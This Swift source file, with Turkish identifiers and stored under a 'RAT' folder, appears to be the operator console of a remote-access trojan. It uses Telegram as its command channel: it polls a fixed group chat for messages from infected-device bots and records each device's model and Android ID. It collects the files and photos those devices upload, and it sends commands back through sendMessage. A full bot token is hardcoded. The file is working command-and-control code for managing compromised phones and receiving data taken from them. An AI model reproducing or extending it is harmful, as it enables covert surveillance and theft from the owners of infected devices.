// Sources/RAT/PollingServisi.swift
// Kesin çözüm:
// 1) offsetKey v2 (eski offset v1 sıfırlanır)
// 2) İlk turda offset=0 ile son 100 mesaj çekilir (cihazlar + txt dosyaları anında dolar)
// 3) Bot filtresi esnek: is_bot veya username içinde dark/leswes/bot ya da "🆔 Cihaz:" etiketi
// 4) 409 / cancelled sessiz yönetilir.

import Foundation
import Observation

actor PollingServisi {
    static let anaBotToken = "9021287879:AAF5evc7ulipcawf71f55G4y9wHJh0i6eJc"
    private static let anaBotUserId: Int64 = 9021287879
    private static let grupChatId: Int64 = -5403554619
    private static let apiBase = "https://api.telegram.org/bot"

    private let store: CihazStore
    private let offsetKey = "rat_polling_offset_v2"
    private var gorev: Task<Void, Never>? = nil
    private var calisiyor = false
    private var ilkTur = true

    init(store: CihazStore) { self.store = store }

    func baslat() {
        guard !calisiyor else { return }
        calisiyor = true
        ilkTur = true
        gorev = Task { [weak self] in
            await self?.dongu()
        }
    }

    func durdur() {
        calisiyor = false
        gorev?.cancel()
        gorev = nil
    }

    func yenidenBaslat() {
        durdur()
        baslat()
    }

    private func offsetOku() -> Int { UserDefaults.standard.integer(forKey: offsetKey) }
    private func offsetYaz(_ v: Int) { UserDefaults.standard.set(v, forKey: offsetKey) }

    private func dongu() async {
        await deleteWebhook()
        var backoffMs: UInt64 = 500
        while !Task.isCancelled && calisiyor {
            do {
                let limit = 100
                let offset = ilkTur ? 0 : offsetOku()
                ilkTur = false
                let (updates, httpKod) = try await getUpdates(offset: offset, limit: limit, timeout: limit == 100 ? 0 : 25)
                if httpKod == 409 {
                    try await Task.sleep(nanoseconds: 3_000_000_000)
                    continue
                }
                if updates.isEmpty {
                    backoffMs = 500
                    continue
                }
                var sonOffset = offset
                var hatali = false
                await MainActor.run {
                    self.store.pollAktif = true
                    self.store.sonHata = nil
                }
                for u in updates {
                    let uid = u.updateId
                    if uid < sonOffset { continue }
                    do {
                        try await isleUpdate(u)
                        sonOffset = uid + 1
                    } catch {
                        hatali = true
                        break
                    }
                }
                if !hatali && sonOffset > offset { offsetYaz(sonOffset) }
                backoffMs = 500
                if updates.count == 100 { continue }
            } catch is CancellationError {
                break
            } catch let e as URLError where e.code == .cancelled {
                break
            } catch {
                if Task.isCancelled { break }
                let msg = "Poll: \(error.localizedDescription)"
                let halaCalisiyor = calisiyor
                await MainActor.run {
                    if halaCalisiyor { self.store.sonHata = msg }
                }
                try? await Task.sleep(nanoseconds: backoffMs * 1_000_000)
                backoffMs = min(backoffMs * 2, 15_000)
            }
        }
        await MainActor.run { self.store.pollAktif = false }
    }

    private func deleteWebhook() async {
        guard let url = URL(string: "\(Self.apiBase)\(Self.anaBotToken)/deleteWebhook") else { return }
        var req = URLRequest(url: url)
        req.httpMethod = "POST"
        _ = try? await URLSession.shared.data(for: req)
    }

    struct TGUpdate: Decodable {
        let update_id: Int
        let message: TGMessage?
        var updateId: Int { update_id }
    }
    struct TGMessage: Decodable {
        let message_id: Int
        let from: TGUser?
        let chat: TGChat
        let date: Int
        let text: String?
        let caption: String?
        let document: TGDocument?
        let photo: [TGPhotoSize]?
    }
    struct TGUser: Decodable {
        let id: Int64
        let is_bot: Bool?
        let username: String?
        let first_name: String?
    }
    struct TGChat: Decodable {
        let id: Int64
        let type: String?
        let title: String?
    }
    struct TGDocument: Decodable {
        let file_id: String
        let file_name: String?
        let mime_type: String?
        let file_size: Int?
    }
    struct TGPhotoSize: Decodable {
        let file_id: String
        let width: Int?
        let height: Int?
        let file_size: Int?
    }
    struct TGGetUpdatesResp: Decodable {
        let ok: Bool
        let result: [TGUpdate]?
        let error_code: Int?
        let description: String?
    }

    private func getUpdates(offset: Int, limit: Int, timeout: Int) async throws -> ([TGUpdate], Int) {
        var comps = URLComponents(string: "\(Self.apiBase)\(Self.anaBotToken)/getUpdates")!
        comps.queryItems = [
            URLQueryItem(name: "offset", value: String(offset)),
            URLQueryItem(name: "limit", value: String(limit)),
            URLQueryItem(name: "timeout", value: String(timeout))
        ]
        var req = URLRequest(url: comps.url!)
        req.timeoutInterval = TimeInterval(timeout + 10)
        let (data, resp) = try await URLSession.shared.data(for: req)
        let http = (resp as? HTTPURLResponse)?.statusCode ?? 0
        if http == 409 { return ([], 409) }
        let decoded = try JSONDecoder().decode(TGGetUpdatesResp.self, from: data)
        if decoded.ok { return (decoded.result ?? [], http) }
        if decoded.error_code == 409 { return ([], 409) }
        throw NSError(domain: "TG", code: decoded.error_code ?? http, userInfo: [NSLocalizedDescriptionKey: decoded.description ?? "getUpdates hata"])
    }

    private func isleUpdate(_ u: TGUpdate) async throws {
        guard let m = u.message else { return }
        guard m.chat.id == Self.grupChatId else { return }
        guard let from = m.from else { return }
        if from.id == Self.anaBotUserId { return }

        let botUsername = from.username ?? "bot_\(from.id)"
        let tarih = Date(timeIntervalSince1970: TimeInterval(m.date))
        let hamMetin = m.text ?? m.caption ?? ""
        let (modelEtiketi, aidEtiketi, govde) = CihazEtiketi.ayristir(hamMetin)

        // Cihaz botu veya etiketli mesaj
        let uname = botUsername.lowercased()
        let cihazBotu = (from.is_bot == true) && (uname.contains("dark") || uname.contains("leswes") || uname.hasSuffix("bot"))
        let etiketli = modelEtiketi != nil || aidEtiketi != nil
        guard cihazBotu || etiketli else { return }

        let payload: Payload
        var rawCaption: String? = nil
        if let doc = m.document {
            let name = doc.file_name ?? "dosya_\(u.update_id)"
            payload = .document(fileID: doc.file_id, fileName: name, mimeType: doc.mime_type)
            rawCaption = m.caption
        } else if let photos = m.photo, let son = photos.last {
            payload = .document(fileID: son.file_id, fileName: "foto_\(m.message_id).jpg", mimeType: "image/jpeg")
            rawCaption = m.caption
        } else {
            payload = .text(govde.isEmpty ? hamMetin : govde)
        }

        let mesaj = CihazMesaji(
            id: "\(u.update_id)-\(m.message_id)",
            tarih: tarih,
            gonderenId: from.id,
            gonderenKullanici: botUsername,
            payload: payload,
            rawCaption: rawCaption
        )

        await MainActor.run {
            let cihaz = self.store.cihazGetir(veyaOlustur: from.id, username: botUsername)
            if let mdl = modelEtiketi, !mdl.isEmpty {
                if cihaz.model == "Bilinmeyen" || cihaz.model != mdl { cihaz.model = mdl }
            }
            if let aid = aidEtiketi, !aid.isEmpty {
                if let eski = cihaz.androidId, eski != aid {
                    let uyari = "⚠️ androidId değişti: \(eski) → \(aid)"
                    if !cihaz.uyarilar.contains(uyari) { cihaz.uyarilar.append(uyari) }
                }
                cihaz.androidId = aid
            }
            self.store.mesajEkle(cihaz: cihaz, mesaj: mesaj)
        }
    }

    static func komutGonder(metin: String) async -> Bool {
        guard let url = URL(string: "\(apiBase)\(anaBotToken)/sendMessage") else { return false }
        var req = URLRequest(url: url)
        req.httpMethod = "POST"
        req.setValue("application/json", forHTTPHeaderField: "Content-Type")
        let body: [String: Any] = ["chat_id": grupChatId, "text": metin]
        do {
            req.httpBody = try JSONSerialization.data(withJSONObject: body, options: [])
            let (data, resp) = try await URLSession.shared.data(for: req)
            let http = (resp as? HTTPURLResponse)?.statusCode ?? 0
            if http != 200 {
                if let s = String(data: data, encoding: .utf8) { print("TG sendMessage hata \(http): \(s)") }
                return false
            }
            return true
        } catch {
            print("TG sendMessage: \(error)")
            return false
        }
    }
}
